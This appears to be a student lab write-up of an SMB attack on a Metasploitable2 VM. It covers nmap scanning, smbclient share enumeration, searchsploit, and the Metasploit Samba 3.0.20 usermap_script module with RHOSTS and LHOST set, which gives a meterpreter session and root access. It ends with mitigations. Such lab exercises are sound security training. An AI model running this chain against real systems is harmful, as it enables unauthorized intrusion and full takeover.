# metasploitable2-SMB-Attack-Chain

# OVERVIEW 

SMB stands for the Server Message Block , which operates between ports 139 over NetBIOS and 445 Directly over TCP. It is commonly used for sharing resources between computers, especially on Windows networks

The exercise to be performed shows how an attacker can gain access to a device over a bad SMB version. 

# Disclaimer

Please do not re-construct the process on actual networks as it would go against the set up law. STAY ETHICAL !!

# 1 INFORMATION GATHERING

* Tools used :

* nmap

* ping

* Target :

* metasploitable2

* port 139,445 - SMB

* Attacker

* Kali Linux

The target was first pinged to see whether it would respond over the network by running  (ping -c 4 <target-ip)
After a successful ping with 0% packet loss nmap [network mapper] was then used to identify the specified port along with its services , the state of the port whether open, closed or filtered

(nmap -p139,445 -sV -sC <target-ip>)





<img width="831" height="381" alt="2026-12-27 17_33_17-Kali VM on ELITEBOOK - Virtual Machine Connection_2" src="https://github.com/user-attachments/assets/468c9cd3-dfbd-4a2c-8f06-d1e9ce38b629" />













* Results

* Port - 139/tcp State - open Service - netbios - ssn Version - Samba smbd 3.x - 4.x

* Port - 445/tcp State - open Service - netbios - ssn Version - samba smbd 3.0.20 - Debian

* smb security mode :

  * account used - guest
 
  * authentication level - user
 
  * challenge response - supported
 

# 2 ENUMARATION


This meant I could then test the smb with the smbclient tool since a guest account can be used , just to test the scope of what could be done .

(smbclient -L //<target-ip>/ -N)

<img width="846" height="319" alt="2026-12-29 13_02_55-Kali VM on ELITEBOOK - Virtual Machine Connection_3" src="https://github.com/user-attachments/assets/6f498e1e-b76d-4b81-8980-c066a155deed" />







* Results :

  * sharename -print$  Type - Disk  Comment - Printer Drivers
 
  * sharename - tmp Type - Disk Comment - oh now!
 
  * sharename - opt Type - Disk Comment -
 
  * sharename - IPC$ Type - IPC Comment - IPC service samba 3.0.20
 
  * sharename - ADMIN$ Type - IPC Comment -

I then tried to gain access to one of the shares such as the tmp (smbclient //<target-ip>/tmp -N

After a successful entry i tried different commands such as to request for specific files in the  directory such as get <filename> but guest users are not authorized to get files but only view them

(smbmap -H <target - ip> ) was tested but failed 

# 3 EXPLOITATION

I then used searchsploit to see whether the version had previous exploits (searchsploit samba 3.0.20)

An exploit title named samba 3.0.20 < 3.0.25 rc 3 - username map script command execution (Metasploit)

I then launched the metasploit framework to get more information about the exploit .

<img width="1073" height="215" alt="2026-12-29 13_06_16-Kali VM on ELITEBOOK - Virtual Machine Connection_4" src="https://github.com/user-attachments/assets/322123f7-b221-4996-9784-cfb98c3efa08" />



* msfconsole

* search samba 3.0.20

* Exploit gained

* use/exploit/multi/samba/usermap_script

* parameters required the RHOSTS <target-ip> , LHOST <attaacker-machine-ip>

* set RHOSTS <target-ip>

* set LHOST <attacker-ip>

* exploit

* The exploit successfully run and a meterpreter session was started

<img width="1370" height="544" alt="2026-12-29 13_08_04-Kali VM on ELITEBOOK - Virtual Machine Connection_5" src="https://github.com/user-attachments/assets/ac01b3d8-3b5c-40e9-a1a5-e7f9fa0da832" />







<img width="282" height="38" alt="2026-12-29 13_10_00-Kali VM on ELITEBOOK - Virtual Machine Connection_6" src="https://github.com/user-attachments/assets/be6f85f8-be60-428a-8c9b-7e48c3d2f371" />




# 4 POST-EXPLOITATION

* FINDINGS

 * Root access was gained

 * All files could be accessed

 * I had read write access on all directories and files

 * IP and MAC address were revealed

 * I had all administrative priviledges

# PRECAUTIONS TO BE TAKEN AGAINST THE SPECIFIED ATTACK

* close ports that aren't being used

* update software regulary

* set up firewalls to filter network traffic

